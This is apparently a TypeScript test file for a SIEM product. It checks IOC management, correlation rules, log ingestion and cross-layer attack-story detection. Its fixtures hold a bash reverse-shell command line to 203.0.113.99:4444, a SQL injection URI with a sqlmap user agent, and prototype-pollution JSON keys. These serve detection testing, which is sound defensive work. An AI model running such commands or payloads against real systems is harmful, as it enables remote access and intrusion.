import {
  BUILTIN_SIEM_RULES,
  siemCorrelationRuleRecordSchema,
  siemEventRecordSchema,
  siemIocRecordSchema,
  untrusted,
  untrustedTextSchema,
} from '@panoptes/core';
import { withRuntimeTestDb } from '@panoptes/db';
import { describe, expect, it } from 'vitest';
import { z } from 'zod';
import { edrCapabilities } from './edr.js';
import { invokeWith } from './invoke.js';
import {
  sanitizeSiemJsonObject,
  siemCapabilities,
  siemIngestOutputSchema,
  siemRuleViewSchema,
} from './siem.js';
import { NOW, ctxFor, expectCode, insertAccount, tokenActor } from './test-support.js';

function toReferenceOutputSchema(schema: z.ZodType) {
  return z.toJSONSchema(schema, {
    io: 'output',
    unrepresentable({ zodSchema }) {
      if (zodSchema instanceof z.ZodDate) return { type: 'string', format: 'date-time' };
      return 'throw';
    },
  });
}

describe('SIEM capabilities', () => {
  it('passes reference JSON schema serialization and hygiene rules for all SIEM capabilities', () => {
    for (const cap of siemCapabilities) {
      const inputJson = JSON.stringify(z.toJSONSchema(cap.input, { io: 'input' }));
      const outputJson = JSON.stringify(toReferenceOutputSchema(cap.output));
      const combined = `${cap.name}\n${cap.title}\n${cap.description}\n${inputJson}\n${outputJson}`;

      expect(
        /"(?:handler|auditOk|_zod|token_hash|session_hash|examples?)"\s*:/.test(combined)
      ).toBe(false);
      expect(
        /\/(?:Users|home|private|tmp)\/|[A-Za-z]:\\\\|127\.0\.0\.1|localhost/.test(combined)
      ).toBe(false);
      expect(/[\w.-]+@[\w.-]+\.[a-z]+/i.test(combined)).toBe(false);
    }

    expect(siemCapabilities.map((c) => c.name)).toEqual([
      'siem.ingest',
      'siem.search',
      'siem.stats',
      'siem.iocs_list',
      'siem.ioc_upsert',
      'siem.ioc_revoke',
      'siem.rules_list',
      'siem.rule_save',
      'siem.attack_stories',
    ]);
  });

  it('manages IOCs and declarative correlation rules with validation and role boundaries', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const triageCtx = ctxFor(
        db,
        tokenActor('00000000-0000-4000-8000-000000000031', ['read', 'triage']),
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000032', ['read']), NOW);

      // Invalid IP IOC fails cleanly with invalid_input.
      await expectCode(
        invokeWith(siemCapabilities, triageCtx, 'siem.ioc_upsert', {
          ioc_type: 'ip',
          ioc_value: 'not-an-ip-address',
          severity: 'high',
        }),
        'invalid_input'
      );

      // Valid IP and CIDR IOCs upsert cleanly.
      const ioc1 = siemIocRecordSchema.parse(
        await invokeWith(siemCapabilities, triageCtx, 'siem.ioc_upsert', {
          ioc_type: 'ip',
          ioc_value: '203.0.113.42',
          severity: 'critical',
          confidence: 95,
          source: 'northwind-threat-feed',
          description: 'Known credential stuffing source',
          tags: ['botnet', 'edge'],
        })
      );
      expect(ioc1.ioc_value).toEqual(untrusted('203.0.113.42'));
      expect(ioc1.active).toBe(true);

      const ioc2 = siemIocRecordSchema.parse(
        await invokeWith(siemCapabilities, triageCtx, 'siem.ioc_upsert', {
          ioc_type: 'cidr',
          ioc_value: '198.51.100.17/24',
          severity: 'high',
          confidence: 80,
          source: 'northwind-threat-feed',
        })
      );
      expect(ioc2.ioc_value).toEqual(untrusted('198.51.100.0/24'));

      const listed = z
        .object({ items: z.array(siemIocRecordSchema), active_count: z.int() })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.iocs_list', {}));
      expect(listed.active_count).toBe(2);
      expect(listed.items).toHaveLength(2);

      // Revoking an IOC deactivates it without deleting audit state.
      const revoked = z
        .object({ id: z.guid(), active: z.boolean() })
        .parse(await invokeWith(siemCapabilities, triageCtx, 'siem.ioc_revoke', { id: ioc2.id }));
      expect(revoked.active).toBe(false);

      const afterRevoke = z
        .object({ items: z.array(siemIocRecordSchema), active_count: z.int() })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.iocs_list', { active_only: true })
        );
      expect(afterRevoke.active_count).toBe(1);
      expect(afterRevoke.items).toHaveLength(1);

      // Non-admin cannot save custom correlation rules.
      await expectCode(
        invokeWith(siemCapabilities, triageCtx, 'siem.rule_save', {
          rule_key: 'custom:admin_probe',
          title: 'Sensitive admin path probe',
          description: 'Detects blocked probes to internal admin paths.',
          severity: 'high',
          enabled: true,
          mitre_techniques: ['T1595'],
          definition: {
            mode: 'single',
            where: [{ field: 'http_path', prefix: '/internal-admin' }],
          },
        }),
        'forbidden'
      );

      // Reject prototype-chain keys in siem.rule_save rule fields.
      for (const badField of ['attrs.__proto__', 'attrs.constructor', 'attrs.prototype']) {
        await expectCode(
          invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
            rule_key: 'custom:proto_reject',
            title: 'Proto field test',
            description: 'Must be rejected by rule schema.',
            severity: 'low',
            enabled: true,
            mitre_techniques: [],
            definition: {
              mode: 'single',
              where: [{ field: badField, exists: true }],
            },
          }),
          'invalid_input'
        );
      }

      // Admin saves a custom zero-regex correlation rule.
      const savedRule = siemCorrelationRuleRecordSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
          rule_key: 'custom:admin_probe',
          title: 'Sensitive admin path probe',
          description: 'Detects blocked probes to internal admin paths.',
          severity: 'high',
          enabled: true,
          mitre_techniques: ['T1595'],
          definition: {
            mode: 'single',
            where: [{ field: 'http_path', prefix: '/internal-admin' }],
          },
        })
      );
      expect(savedRule.rule_key).toBe('custom:admin_probe');
      expect(savedRule.builtin).toBe(false);

      const rules = z
        .object({
          items: z.array(siemRuleViewSchema),
          builtin_count: z.int(),
          custom_count: z.int(),
          enabled_count: z.int(),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.rules_list', {}));
      expect(rules.builtin_count).toBe(BUILTIN_SIEM_RULES.length);
      expect(rules.custom_count).toBe(1);
      expect(rules.items.some((r) => r.rule_key === 'custom:admin_probe')).toBe(true);
    }));

  it('ingests multi-format SIEM logs, updates rollups atomically, matches IOCs and rules, searches with partition pruning, and correlates cross-layer attack stories', () =>
    withRuntimeTestDb(async (db) => {
      const accountId = await insertAccount(db, { role: 'admin' });
      const adminCtx = ctxFor(
        db,
        { kind: 'account', id: accountId, scopes: ['read', 'triage', 'run', 'admin'] },
        NOW
      );
      const readCtx = ctxFor(db, tokenActor('00000000-0000-4000-8000-000000000041', ['read']), NOW);

      // Seed an IOC and a custom rule.
      await invokeWith(siemCapabilities, adminCtx, 'siem.ioc_upsert', {
        ioc_type: 'ip',
        ioc_value: '203.0.113.99',
        severity: 'critical',
        confidence: 98,
        source: 'northwind-feed',
      });
      await invokeWith(siemCapabilities, adminCtx, 'siem.rule_save', {
        rule_key: 'custom:waf_sqli_block',
        title: 'WAF SQLi block rule hit',
        description: 'Fires when WAF blocks a SQL injection request.',
        severity: 'high',
        enabled: true,
        mitre_techniques: ['T1190'],
        definition: {
          mode: 'single',
          where: [
            { field: 'source_type', equals: 'waf_http' },
            { field: 'waf_rule_id', equals: 'waf-sqli-101' },
          ],
        },
      });

      const t1 = new Date(NOW.getTime() - 180_000).toISOString();
      const t2 = new Date(NOW.getTime() - 120_000).toISOString();
      const wafRecord = {
        RayID: 'ray-987654321',
        EdgeStartTimestamp: t1,
        ClientIP: '203.0.113.99',
        ClientRequestHost: 'api-edge-01.example.com',
        ClientRequestMethod: 'GET',
        ClientRequestURI: '/api/v1/orders?id=1%20UNION%20SELECT%201',
        EdgeResponseStatus: 403,
        FirewallMatchesActions: ['block'],
        FirewallMatchesRuleIDs: ['waf-sqli-101'],
        ClientRequestUserAgent: 'sqlmap/1.8',
      };
      const cloudAuditRecord = {
        eventTime: t2,
        eventSource: 'iam.amazonaws.com',
        eventName: 'CreateAccessKey',
        awsRegion: 'us-east-1',
        sourceIPAddress: '203.0.113.99',
        userIdentity: { arn: 'arn:aws:iam::111122223333:user/compromised-svc' },
        requestParameters: { userName: 'northwind-deploy' },
      };

      const ingestRes = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'auto',
          source_name: 'edge-waf',
          records: [wafRecord, cloudAuditRecord, 'not a valid log format line'],
        })
      );

      expect(ingestRes.received).toBe(3);
      expect(ingestRes.accepted).toBe(2);
      expect(ingestRes.inserted).toBe(2);
      expect(ingestRes.duplicates).toBe(0);
      expect(ingestRes.rejected).toBe(1);
      expect(ingestRes.ioc_hits).toBeGreaterThanOrEqual(2);
      expect(ingestRes.rule_hits).toBeGreaterThanOrEqual(1);

      // Re-ingesting the same records is idempotent and does not double-count rollups.
      const dupRes = siemIngestOutputSchema.parse(
        await invokeWith(siemCapabilities, adminCtx, 'siem.ingest', {
          format: 'auto',
          source_name: 'edge-waf',
          records: [wafRecord, cloudAuditRecord],
        })
      );
      expect(dupRes.inserted).toBe(0);
      expect(dupRes.duplicates).toBe(2);

      // Search with filters and untrusted projection.
      const searchRes = z
        .object({ items: z.array(siemEventRecordSchema), total_in_window: z.int() })
        .parse(
          await invokeWith(siemCapabilities, readCtx, 'siem.search', {
            source_type: 'waf_http',
            waf_rule_id: 'waf-sqli-101',
            src_ip: '203.0.113.99',
          })
        );
      expect(searchRes.total_in_window).toBe(1);
      expect(searchRes.items).toHaveLength(1);
      expect(searchRes.items[0]?.host).toEqual(untrusted('api-edge-01.example.com'));
      expect(searchRes.items[0]?.waf_rule_id).toEqual(untrusted('waf-sqli-101'));

      // Verify stats rollups and partition counts.
      const stats = z
        .object({
          hours: z.int(),
          total_events: z.string(),
          error_events: z.string(),
          blocked_events: z.string(),
          high_crit_events: z.string(),
          avg_eps: z.number(),
          by_source: z.array(
            z.object({
              source_type: z.string(),
              source_name: untrustedTextSchema,
              event_count: z.string(),
              blocked_count: z.string(),
              high_crit_count: z.string(),
            })
          ),
          hourly: z.array(
            z.object({
              bucket_start: z.date(),
              event_count: z.string(),
              error_count: z.string(),
              blocked_count: z.string(),
              high_crit_count: z.string(),
            })
          ),
          siem_partition_count: z.int(),
          edr_partition_count: z.int(),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.stats', { hours: 24 }));

      expect(stats.total_events).toBe('2');
      expect(stats.blocked_events).toBe('1');
      expect(stats.siem_partition_count).toBeGreaterThanOrEqual(2);
      expect(stats.edr_partition_count).toBeGreaterThanOrEqual(2);
      expect(stats.by_source.length).toBeGreaterThanOrEqual(2);

      // Ingest a matching eBPF EDR shell-spawn detection on the exact same host to trigger a cross-layer attack story.
      await invokeWith(edrCapabilities, adminCtx, 'edr.ingest', {
        producer: 'panoptes_ebpf',
        events: [
          {
            producer: 'panoptes_ebpf',
            event_kind: 'process_exec',
            host: 'api-edge-01.example.com',
            observed_at: new Date(NOW.getTime() - 90_000).toISOString(),
            pid: 500,
            ppid: 1,
            uid: 1000,
            gid: 1000,
            comm: 'nginx',
            exe: '/usr/sbin/nginx',
          },
          {
            producer: 'panoptes_ebpf',
            event_kind: 'process_exec',
            host: 'api-edge-01.example.com',
            observed_at: new Date(NOW.getTime() - 30_000).toISOString(),
            pid: 510,
            ppid: 500,
            uid: 1000,
            gid: 1000,
            comm: 'bash',
            exe: '/bin/bash',
            cmdline: 'bash -i >& /dev/tcp/203.0.113.99/4444 0>&1',
          },
        ],
      });

      const storiesRes = z
        .object({
          stories: z.array(
            z.object({
              story_id: z.string(),
              title: untrustedTextSchema,
              severity: z.string(),
              confidence: z.number(),
              shared_entities: z.array(untrustedTextSchema),
              layers: z.array(z.string()),
              mitre_techniques: z.array(z.string()),
              summary: untrustedTextSchema,
              timeline: z.array(
                z.object({
                  at: z.string(),
                  layer: z.string(),
                  title: untrustedTextSchema,
                  severity: z.string(),
                })
              ),
              temporary_mitigation_guidance: z.string(),
              root_cause_remediation_guidance: z.string(),
            })
          ),
        })
        .parse(await invokeWith(siemCapabilities, readCtx, 'siem.attack_stories', { hours: 24 }));

      expect(storiesRes.stories.length).toBeGreaterThanOrEqual(1);
      const crossLayer = storiesRes.stories.find(
        (s) => s.layers.includes('waf_siem') && s.layers.includes('ebpf_edr')
      );
      expect(crossLayer).toBeDefined();
      expect(crossLayer?.severity).toBe('critical');
      expect(crossLayer?.temporary_mitigation_guidance).toContain('temporary perimeter mitigation');
      expect(crossLayer?.root_cause_remediation_guidance.length).toBeGreaterThan(20);
    }));

  it('strips __proto__, constructor, and prototype keys in sanitizeSiemJsonObject without prototype pollution', () => {
    const hostile = JSON.parse(
      '{"__proto__":{"polluted":true},"constructor":{"bad":1},"prototype":{"bad":2},"__pro\\u0000to__":{"Sneaky":1},"nested":{"__proto__":{"deep":true},"ok":"yes"},"safe":"value"}'
    ) as Record<string, unknown>;
    const cleaned = sanitizeSiemJsonObject(hostile);
    expect(Object.getPrototypeOf(cleaned)).toBe(Object.prototype);
    expect(Object.keys(cleaned)).toEqual(['nested', 'safe']);
    expect(cleaned.safe).toBe('value');
    expect(Object.keys(cleaned.nested as Record<string, unknown>)).toEqual(['ok']);
    expect(({} as Record<string, unknown>).polluted).toBeUndefined();
    expect(({} as Record<string, unknown>).deep).toBeUndefined();
  });
});
